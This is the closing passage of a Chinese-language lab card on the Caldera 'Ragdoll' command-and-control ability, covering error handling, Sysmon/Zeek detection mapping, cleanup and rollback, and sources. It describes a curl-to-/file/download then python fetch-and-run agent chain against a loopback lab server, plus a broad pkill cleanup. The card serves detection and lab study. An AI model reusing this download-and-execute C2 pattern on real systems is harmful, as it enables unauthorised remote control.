| `contact_port` 越界、`timeout` 非 1–3600、`payload_file` 含 `/` 或 `..`、`contact_html` 不以 `/` 开头 | 合并后配置校验失败 | 1 或 3 | `E_ARG` / `E_VERIFY` |
| 读取 ability/配置文件或写 `--render -o` 被拒 | 不修改现有文件 | 4 | `E_PERM` |
| 上游 `Ragdoll` 在离线靶场执行 `pip install requests beautifulsoup4` | 离线时依赖安装失败，后续 `python ragdoll.py` 无法启动；链状态为 `ERROR(1)`，且失败会写入 shell/包管理器日志 | 靶场侧 | 非本卡脚本退出码；本卡最小示例不使用 `pip` |
| `cleanup` 使用 `pkill -f <AGENT_NAME>` 且名称过宽 | 同机命令行含该串的其他进程也会被结束；落盘脚本文件本身不会被 `pkill` 删除 | 靶场侧 | 需按库内清理与回滚步骤核对进程与文件 |

## 对应检测观测

以下按清单行「ability 执行命令与 `cleanup` 反向动作成对观测、`payloads` 触发的下载 URL 与落盘路径、executor 进程树」整理，并结合 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 与 [部署与 contact 对照](../caldera/部署与contact对照.md)。本卡为静态文档核对，未在靶场采集事件，规则名与阈值**写卡时回填**；具体字段以目标系统版本与采集配置为准。

- **执行与 `cleanup` 成对观测**：同一 `paw`、同一 `ability.id` 的链路先出现 `status=EXECUTE(-3)` 的 `command` link，操作结束或链路清理阶段再出现 `cleanup=1`、`jitter=2` 的反向 link（[planning_svc.py](../../Caldera/app/service/planning_svc.py) 第 380–389 行）。日志侧把 Caldera 服务端 link 记录与主机进程创建/终止事件按 `paw` 与 `ability_id` 关联：例如 `sh` 启动 `curl`/`python` 后，伴随 `pkill -f cskf-lab-agent` 的进程终止，形成「同一测试进程名 + 短时配对」的形态。误报来自正常运维脚本的启动/停止对；判读需结合命令行中的 `file:`/`platform:` 请求头与本地回环地址。对应规则名与阈值**写卡时回填**。
- **`payloads`/下载 URL 与落盘路径**：上游 `Ragdoll` 与最小示例都触发 `POST #{app.contact.http}/file/download`，带请求头 `file:<PAYLOAD_FILE>` 与 `platform:<platform>`；靶场展开后为 `POST http://127.0.0.1:8888/file/download`，响应体写入当前工作目录下的 `<PAYLOAD_FILE>`（上游 `ragdoll.py`，本卡示例 `cskf-lab-agent.py`）。`stockpile_svc.dynamically_compile` 对 Go 源码还会编译出 `<name>-<platform>` 形式的下载名。Web 访问日志（Zeek `http.log`、Suricata `eve.json` 的 `http` 字段、自建测试服务访问日志）可见固定路径 `/file/download` 与 `file`/`platform` 头；主机侧 Sysmon 事件 ID 11（`FileCreate`）记录落盘文件名与目录，事件 ID 15（`FileStreamDetected`）可补充下载来源信息（Zone.Identifier 仅在经过相应下载路径时产生）。若声明了 executor 层 `payloads`/`uploads`，还要核对 `contact_svc._get_instructions` 下发指令中的 `payloads`/`uploads` 字段与 `#{payload:<uuid>}` 替换后的文件名，以及 `delete_payload` 为真时执行后的载荷删除动作；清理 link 不重复投递载荷。对应规则名与阈值**写卡时回填**。
- **executor 进程树（sh/powershell/cmd/python）**：`platforms.<platform>.<executor>` 决定落地进程链。`darwin`/`linux` 的 `sh` 常见链为 `agent/sh → curl → python`（上游另含 `pip`）；`windows` 的 `psh` 常见 `powershell.exe →` 子进程，`cmd` 常见 `cmd.exe →` 子进程，`python` executor 直接起 `python.exe`。Sysmon 事件 ID 1（`ProcessCreate`）与安全日志 4688 的 `ParentImage`/`Image`/`CommandLine` 可还原父子关系；事件 ID 3（`NetworkConnect`）把发起 `/file/download` 的 `curl`/`powershell` 进程与 `127.0.0.1:8888` 关联；事件 ID 22（`DnsQuery`）在本地回环场景下通常无外部 DNS 查询，若出现外部域名解析则说明配置已越出本卡边界。字段说明见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)。
- **接触点轮询节律**：`Ragdoll` 与最小示例在下载后以 `python <PAYLOAD_FILE> -W $server#{app.contact.html}` 访问 HTML 接触点（默认 `/weather`，见 [contact_html.py](../../Caldera/app/contacts/contact_html.py) 与 [HTTP接触点服务](../caldera/HTTP接触点服务.md)）：任意 HTTP 方法访问该路径，响应模板 `weather.html` 内嵌 Base64 编码的 `paw`/`sleep`/`watchdog`/`instructions`；HTTP 接触点另注册 `POST /beacon`（[contact_http.py](../../Caldera/app/contacts/contact_http.py)）。Web 日志可按固定路径 `/weather`、页面内高熵 Base64 串和近似周期轮询识别；与 `/file/download` 同 `paw` 串联可确认下载与上线属同一链路。
- **ATT&CK 随 `technique.attack_id` 回填**：`Ragdoll` 的 `technique.attack_id: T1071.001`（Application Layer Protocol: Web Protocols，命令与控制战术，<https://attack.mitre.org/techniques/T1071/001/>）在生成 link 时进入 `link.ability.technique_id` 与 `Fact.technique_id`（[c_link.py](../../Caldera/app/objects/secondclass/c_link.py) 第 284–286 行），可在报告与检测映射中直接回填；下载落盘与执行阶段另关联 T1105（Ingress Tool Transfer）、T1059（Command and Scripting Interpreter，按 `sh`/`psh`/`cmd`/`python` 细分）与 T1071.001 的 Web 协议通道，具体编号按实际部署的 ATT&CK 版本核对。库内衔接见 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 与 [控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)；本卡专属检测规则名与阈值**写卡时回填**，不编造未入库规则。

## 清理与回滚

- 停止靶场链路：先在 Caldera 操作视图结束本次 operation 并触发 cleanup link，确认 `<CLEANUP_CMD>` 对应的反向动作在隔离靶机执行；再用 `ps`/`Get-Process` 核对测试进程已退出，检查进程命令行中不再含 `cskf-lab-agent`。
- 删除落盘与渲染产物：删除 `/file/download` 在靶机当前工作目录生成的 `<PAYLOAD_FILE>`（上游对应 `ragdoll.py`）、`-o` 输出的 `cskf-lab-ability.yml`、临时 `cskf.json`、重定向的 `stderr` JSONL 日志与 `python -m py_compile` 产生的 `__pycache__`；`pkill`/`taskkill` 只结束进程，不删除落盘文件，必须单独核对并删除。
- 恢复 Caldera 配置：把 `Caldera/conf/default.yml`（或靶场覆盖配置）中的 `app.contact.http` 与 `app.contact.html` 恢复为实验前值；从 `agents.yml` 的 `deployments`/`bootstrap_abilities` 中移除本次新增的 `<ABILITY_ID>`；若启用了临时 ability 目录或 Stockpile 覆盖文件，删除该副本并确认 `ability_refresh` 后不再出现该能力。
- 关闭自建测试服务：停止仅在 `127.0.0.1:8888` 监听的 `/file/download` 与 `/weather` 测试服务，删除其测试脚本、测试证书与临时目录；用 `ss -ltnp` 或 `netstat -ano` 确认端口不再监听，复验防火墙规则与实验前一致。
- 环境与证据复验：清除临时 shell 变量 `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_ABILITY_ID ...`（PowerShell 用 `Remove-Item Env:CSKF_*`）；若为采集临时启用 Sysmon、ETW 或代理日志，恢复备份配置并删除含测试命令行的采集副本。若宽泛 `cleanup` 误伤了同机进程，以实验前快照恢复隔离靶机并收紧 `<CLEANUP_CMD>` 的进程名匹配范围。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-89 需求行与交付约定。
- [控制通道与远程任务代码卡 README](../README.md)：目录导航与用途说明（本次按任务限制只写目标卡文件，未改 README 与交接清单）。
- [Caldera 能力链、接触点与 adversary 配置注释](../../Caldera能力链与adversary配置注释.md)：Ragdoll YAML 逐行注释、接触点配置与 link 状态机导读。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[部署与 contact 对照](../caldera/部署与contact对照.md)、[HTTP 接触点服务](../caldera/HTTP接触点服务.md)：检测字段、日志前提与靶场停止条件。

### 上游归档源码与配置（静态摘录，取得日期 2026-12-20）

| 库内相对路径 | 核对内容 | 上游版本与许可 |
| --- | --- | --- |
| [Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml](../../Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml) | `Ragdoll` 必填顶层键、`technique.attack_id`、`darwin`/`linux` 的 `sh` executor、`#{app.contact.http}`/`#{app.contact.html}`、`/file/download`、`cleanup: pkill -f ragdoll` | Stockpile 提交 `996ec41cd1c5d1c7cc09e620fc55dabe5aefd9cc`，Apache-2.0 |
| [Caldera/app/objects/c_ability.py](../../Caldera/app/objects/c_ability.py) | `AbilitySchema`、`fix_id`、`build_ability`、`Ability.__init__` 默认值、`add_executor`/`find_executors`、`store` 同名处理 | Caldera 提交 `c6de8f6ae31e4913e7fe7903cf04e6923bb0296b`，Apache-2.0 |
| [Stockpile/app/stockpile_svc.py](../../Stockpile/app/stockpile_svc.py) | `dynamically_compile(headers)` 的 `file`/`platform` 与 Go 编译输出、`load_c2_config` 的 `*.yml` 加载 | 同上 Stockpile 提交，Apache-2.0 |
| [Caldera/app/objects/c_agent.py](../../Caldera/app/objects/c_agent.py) | `Agent.RESERVED`、`Agent.replace` 解码与替换顺序、`_replace_payload_data` | 同上 Caldera 提交，Apache-2.0 |
| [Caldera/app/service/planning_svc.py](../../Caldera/app/service/planning_svc.py) | `_generate_links`、`_generate_cleanup_links` 的 cleanup link 生成、去重、`cleanup=1`/`jitter=2` | 同上 Caldera 提交，Apache-2.0 |
| [Caldera/app/utility/base_planning_svc.py](../../Caldera/app/utility/base_planning_svc.py) | `re_variable`、全局变量判定、`add_test_variants` 与 `_build_single_test_variant` | 同上 Caldera 提交，Apache-2.0 |
| [Caldera/app/objects/secondclass/c_link.py](../../Caldera/app/objects/secondclass/c_link.py)、[c_requirement.py](../../Caldera/app/objects/secondclass/c_requirement.py) | link 状态机、`Link.parse` 的 parsers 语义、`RequirementSchema` 字段 | 同上 Caldera 提交，Apache-2.0 |
| [Stockpile/data/abilities/persistence/fbde845d-6c6c-4a46-9501-be18c3425e43.yml](../../Stockpile/data/abilities/persistence/fbde845d-6c6c-4a46-9501-be18c3425e43.yml)、[Stockpile/data/abilities/execution/ece5dde3-d370-4c20-b213-a1f424aa8d03.yml](../../Stockpile/data/abilities/execution/ece5dde3-d370-4c20-b213-a1f424aa8d03.yml) | 可选键 `payloads`/`uploads`/`parsers`/`timeout`/`repeatable`/`delete_payload`/`requirements`/`singleton` 的实际写法 | 同上 Stockpile 提交，Apache-2.0 |
| [Caldera/conf/default.yml](../../Caldera/conf/default.yml)、[contact_http.py](../../Caldera/app/contacts/contact_http.py)、[contact_html.py](../../Caldera/app/contacts/contact_html.py) | `app.contact.http`/`app.contact.html` 默认值与 `/beacon`、`/weather` 路由 | 同上 Caldera 提交，Apache-2.0 |

### 许可

本卡说明文字、最小示例 YAML 与 `ability_check.py` 为项目原创内容，采用 MIT 许可；上游 `Ragdoll` YAML、Caldera 与 Stockpile 源码片段仅作静态摘录与字段核对，遵守各自 Apache-2.0 许可与署名要求，未复制其完整插件目录、二进制载荷或可执行安装步骤。MITRE ATT&CK 编号与名称归 The MITRE Corporation 所有，仅作出处标注。本卡不含真实 C2 地址、令牌、凭据、密钥与真实载荷；示例中的 `127.0.0.1:8888`、`/weather`、`cskf-lab-*` 与示例 UUID 均为虚构隔离靶场值。

取得日期：2026-12-22（库内上游源码归档取得日期 2026-12-20）。
